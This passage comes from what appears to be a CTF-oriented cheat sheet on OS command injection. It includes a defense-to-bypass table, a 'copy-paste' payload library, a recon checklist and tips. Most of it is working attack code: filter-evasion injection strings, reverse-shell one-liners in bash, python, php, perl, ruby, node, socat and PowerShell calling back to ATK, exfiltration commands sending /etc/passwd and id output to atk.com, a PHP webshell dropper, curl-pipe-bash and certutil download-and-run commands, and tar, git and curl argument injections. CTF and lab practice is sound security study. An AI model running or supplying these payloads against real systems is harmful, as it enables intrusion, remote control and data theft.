7. RCE confirmed → reverse shell §8 → TTY upgrade §9 → enum → flag
   ↓
   Stuck on egress? → bind shell §10 or file write §5.4
   Stuck on TTY?    → socat §9.3
```

---

## 15. Defense → bypass quick map

| Defense                                            | Bypass                                                |
|----------------------------------------------------|-------------------------------------------------------|
| `escapeshellarg`                                    | Adjacent unescaped concat — arg injection             |
| `escapeshellcmd`                                    | Argument-injection (-r curl, --checkpoint tar)         |
| `shell=False` (subprocess) + array                  | Arg injection if user input is one arg                |
| Allowlist of chars `[a-zA-Z0-9.]`                   | Stuck unless arg injection or eval sink                |
| Allowlist of words                                  | Hex/base64/wildcard variants                          |
| Container w/ limited tools                          | `/dev/tcp/` bash builtin; busybox subset              |
| No outbound egress                                  | File write to webroot; bind shell                     |
| `noexec` mount                                      | Interpreter (python/perl) still runs                  |
| AppArmor / SELinux                                  | Restricts only certain syscalls; shell still works    |
| WAF blocks `bash`                                   | `/?in/?ash`, `${0:1:1}ash`, base64                    |
| WAF blocks `cat`                                    | `ca\\t`, `c''at`, `head`, `tac`, `nl`, `od`            |
| WAF blocks `|`, `;`, `&`                           | `%0a` newline, `$()`, backticks, `||`                  |
| `disable_functions=system,exec,...`                 | Imagick / mail w/ -X / putenv LD_PRELOAD              |

---

## 16. Payload library (copy-paste)

### 16.1 Universal first-shot probes

```
;id
|id
||id
&&id
$(id)
`id`
%0aid
%0d%0aid
%0a$(id)
```

### 16.2 Blind detection

```
;sleep 5
|sleep 5
$(sleep 5)
`sleep 5`
;curl http://CB.atk.com
$(curl http://CB.atk.com)
;host x.atk.com
;nslookup x.atk.com
%0acurl%20http://CB.atk.com
```

### 16.3 Space-bypass payloads

```
{cat,/etc/passwd}
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd
cat</etc/passwd
{cat,/etc/passwd}
ls$IFS-la
ls%09-la
ls%0a-la
```

### 16.4 Keyword-bypass payloads

```
/???/c?t /etc/passwd
/???/?at /etc/passwd
/bin/c''at /etc/passwd
ca''t /etc/passwd
ca\t /etc/passwd
ca$@t /etc/passwd
$(echo Y2F0IC9ldGMvcGFzc3dk|base64 -d)
bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dk)
```

### 16.5 Full filter-bypass reverse shell

```
{echo,YmFzaCAtaSA+JiAvZGV2L3RjcC9BVEsvOTk5OSAwPiYx}|{base64,-d}|{bash,-i}
```

### 16.6 Bash reverse shell (URL-encoded)

```
bash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2FATK%2F9999%200%3E%261%27
```

### 16.7 Argument injection — curl

```
;curl%20http://atk.com%20-o%20/tmp/sh%20--upload-file%20/etc/passwd
URL=" -K /etc/passwd"                  (-K loads config from file → error contains content)
URL="atk.com -o /var/www/html/sh.php --create-dirs"
```

### 16.8 Argument injection — tar

```
USER='--checkpoint=1 --checkpoint-action=exec=sh\\ /tmp/sh.sh'
```

### 16.9 Argument injection — git

```
USER='--upload-pack=sh /tmp/x.sh'
```

### 16.10 OOB exfil one-shot

```
curl http://atk.com/$(id|base64 -w0|head -c200)
$(curl http://atk.com/?d=$(cat /etc/passwd|base64 -w0))
host $(id|base64 -w0|head -c50).atk.com
```

### 16.11 Reverse shells — pick by language (host = ATK, port = 9999)

```bash
# bash
bash -c 'bash -i >& /dev/tcp/ATK/9999 0>&1'

# nc (legacy)
nc -e /bin/bash ATK 9999

# nc (OpenBSD)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc ATK 9999 >/tmp/f

# python3
python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("ATK",9999));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("bash")'

# php
php -r '$s=fsockopen("ATK",9999);exec("/bin/sh -i <&3 >&3 2>&3");'

# perl
perl -e 'use Socket;$i="ATK";$p=9999;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# ruby
ruby -rsocket -e 'f=TCPSocket.open("ATK","9999").to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'

# node
node -e 'require("child_process").exec("bash -c \\"bash -i >& /dev/tcp/ATK/9999 0>&1\\"")'

# socat (cleanest)
socat tcp-connect:ATK:9999 exec:bash,pty,stderr,setsid,sigint,sane
```

### 16.12 TTY upgrade sequence (after callback)

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm-256color
# Ctrl+Z (back to attacker shell)
stty raw -echo; fg
# Press Enter twice
```

### 16.13 File-write webshell exfil

```
;echo '<?php system($_GET[0]);?>' > /var/www/html/x.php
;curl http://target.com/x.php?0=id
```

### 16.14 Memory-only RCE (no disk)

```
;bash -c "$(curl -s http://atk/payload.sh)"
;wget -qO- http://atk/p.sh|bash
;python3 -c "$(curl -s http://atk/p.py)"
```

### 16.15 Windows reverse shell one-liners

```
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATK',9999);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sbt=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()"

certutil -urlcache -split -f http://atk/sh.exe %TEMP%\sh.exe && %TEMP%\sh.exe
```

### 16.16 Chained filter-bypass payload (real world)

```
$IFS$9{c,a,t}$IFS$9/etc/passwd
```

Equivalent to `cat /etc/passwd` with no literal space.

### 16.17 Hex-only payload

```
$(printf "\\x63\\x61\\x74\\x20\\x2f\\x65\\x74\\x63\\x2f\\x70\\x61\\x73\\x73\\x77\\x64")
```

---

## 17. Pre-attack recon checklist

1. **Identify every server-side action** that takes user input (network probes, file ops, transformations, log views, "convert", "render", "scan", "import").
2. **For each: identify the language** (PHP / Python / Node / Ruby / Java / Go / Perl / .NET / shell script).
3. **Test in-band injection** with `;id` family.
4. **If no in-band**: test blind with `;sleep 5` and OOB `;curl http://CB.atk.com`.
5. **If still no**: check if shell isn't involved → arg-injection candidate. Identify the binary being called.
6. **Read source/man page** of that binary for dangerous flags.
7. **Identify filter behavior**: send `<`, `|`, `;`, `&`, space, slash, dot individually.
8. **Test keyword filtering** with `cat`, `bash`, `id`, `sh`, `curl`, `nc`.
9. **Set up listener** (nc / socat) AND OOB (Collaborator) before throwing payloads.
10. **For Windows**: check cmd.exe vs PowerShell context — both have different metacharacters.
11. **Test base64 + bash -c trick** when alphanumeric-only filter.
12. **Try `${IFS}` and `{cat,/etc/passwd}` braced expansions** as space-bypass workhorses.

---

## 18. One-request fingerprint spray

Single Burp Repeater request mixing multiple separators:

```
PROBE=";`%0a$(test)|&&"  + sleep / curl probes appended
```

For example:

```
?host=test%0a%60id%60%3B%24%28id%29%7Cid%26%26id%3Bsleep+5
```

The response time tells you if any of `;`, `|`, `&`, newline, `$()`, backticks fired (sleep ran). If sleep fired → confirmed shell injection. Then narrow which separator survived.

---

## 19. Common gotchas & one-liners

- **`id` works everywhere** as a quick "did it run?" probe. Output `uid=1000(www-data) gid=1000(www-data) ...`.
- **`sleep` time-based blind always works** for sleep ≥3s (5s safer against jitter).
- **For OOB**, use Burp Collaborator or interactsh — `host x.atk.com` works even when `curl` is missing.
- **`/dev/tcp/host/port`** is a **bash builtin** — works without `curl`/`wget`/`nc`. Universal egress.
- **Base64 + `bash -c "..."` is the universal "bypass any filter"** payload because the inner b64 has no shell metachars.
- **`{cat,/etc/passwd}` (brace expansion)** is the cleanest space bypass.
- **`${IFS}` requires `${IFS%??}` or `$IFS$9` trailing trick** when followed by alphanumerics that concat.
- **For arg injection**: read the man page of the binary. Look for `--exec`, `--upload-file`, `-K`, `-o`, `--config`.
- **Java `Runtime.exec(String)`** is arg-injectable, not shell-injectable. `ProcessBuilder("sh","-c",x)` IS shell-injectable.
- **Node `child_process.exec`** is shell-mode by default; `spawn` requires `{shell:true}`.
- **PHP `system` echoes the command output**. Don't be surprised when bypass payloads "leak" output.
- **PHP `escapeshellarg` then concat with space** → arg injection.
- **`curl -K file`** loads config from file; errors leak content. Useful when no shell.
- **`find . -exec id \\;`** runs `id` for every file found — works even without `;` separator if the sink is find.
- **`tar` `--checkpoint-action`** = universal RCE when input flows to tar.
- **Always set up a listener** before throwing reverse shell. Sounds obvious; under CTF time pressure, easy to forget.
- **TTY upgrade matters** for tab completion, history, Ctrl-C without losing shell.
- **`stty raw -echo; fg`** finishes the upgrade after Python pty spawn.
- **socat-to-socat is the best TTY shell** — no manual upgrade needed.
- **Reverse shell over HTTPS**: `socat openssl-connect:atk:443,verify=0 exec:bash,pty,stderr,setsid,sigint,sane`.
- **WAFs often miss URL-encoded `%0a` newlines** — try newline-as-separator first.
- **Windows: `^` is the escape char**. `who^ami` = `whoami` to cmd.exe.
- **Save your reverse-shell one-liner library** — copy-paste during CTF.
- **`gtfobins`** for any binary you find SUID/sudo-allowed in post-shell privesc.
- **`lolbas`** for Windows post-shell.
- **For container CTFs**: check `/.dockerenv`, `/proc/1/cgroup`, `cat /proc/self/cgroup` to detect Docker. Then container-escape-specific techniques.
- **Bash builtin `read -p` for prompt** works in restricted shells.
- **`xxd -r` + hex pipe** decodes hex; useful for character-only filter bypass.
- **Some apps strip newlines before passing to shell** — try `%0a`, `%0d`, `%0d%0a`, `%85` (NEL).
- **For OOB exfil with no curl**: `getent hosts $data.atk.com` works (uses NSS → DNS).
- **`exec 3<>/dev/tcp/atk/4444; echo "GET /?d=$(id|base64 -w0) HTTP/1.0\r\n\r\n" >&3`** for pure-bash HTTP exfil.
- **Privesc after shell**: `linpeas.sh` / `winPEAS` / `pspy64` / `LinEnum.sh` / `lse.sh`.
- **Test `sudo -l` first** — often free root.
- **Check writable `PATH` dirs** — drop a binary, escalate.

---

## 20. Sources / further reading (keep offline)

- **HackTricks /pentesting-web/command-injection** — the reference.
- **PayloadsAllTheThings/Command Injection** — payload list.
- **OWASP — Command Injection cheat sheet**.
- **GTFOBins** (gtfobins.github.io) — SUID / sudo escape per binary.
- **LOLBAS** (lolbas-project.github.io) — Windows native binaries abuse.
- **commix GitHub** — tool + docs.
- **PortSwigger Web Security Academy — OS Command Injection** (5 labs).
- **PortSwigger Web Security Academy — Argument Injection** research.
- **HackerOne disclosed reports** — search "command injection", "RCE via". Look at curl/wget/tar/git arg-inj examples.
- **revshells.com** — interactive builder.
- **TryHackMe rooms** — "Command Injection", "Linux Privesc", "Windows Privesc".
- **HackTheBox** — search box list for cmd-injection challenges.
- **CTFtime writeups** — search "RCE", "command injection".
- **PortSwigger blog** — argument injection research (curl, git, etc.).
- **PHP Argument Injection in url scheme handlers** (CVE-2024-1874).
- **CVE-2016-3714 (ImageTragick)** writeups.
- **CVE-2021-44228 (Log4Shell)** writeups — bash-encoded JNDI payload.
- **CVE-2024-32002 (git)** — argument injection chain.
- **SwissSky's PayloadsAllTheThings GitHub** — keep cloned.

---

**Print this. Drill the §0 5-step recon + §17 decision tree until you can fingerprint sink type + filter set in <60 seconds. Hard cmd-injection CTF = the same `;id` you already know, behind one more filter layer or shellless sink. The base64 + brace-expansion + `${IFS}` trio bypasses 80% of CTF filters; argument-injection (tar/curl/git/find) wins when shell metachars are fully blocked.**
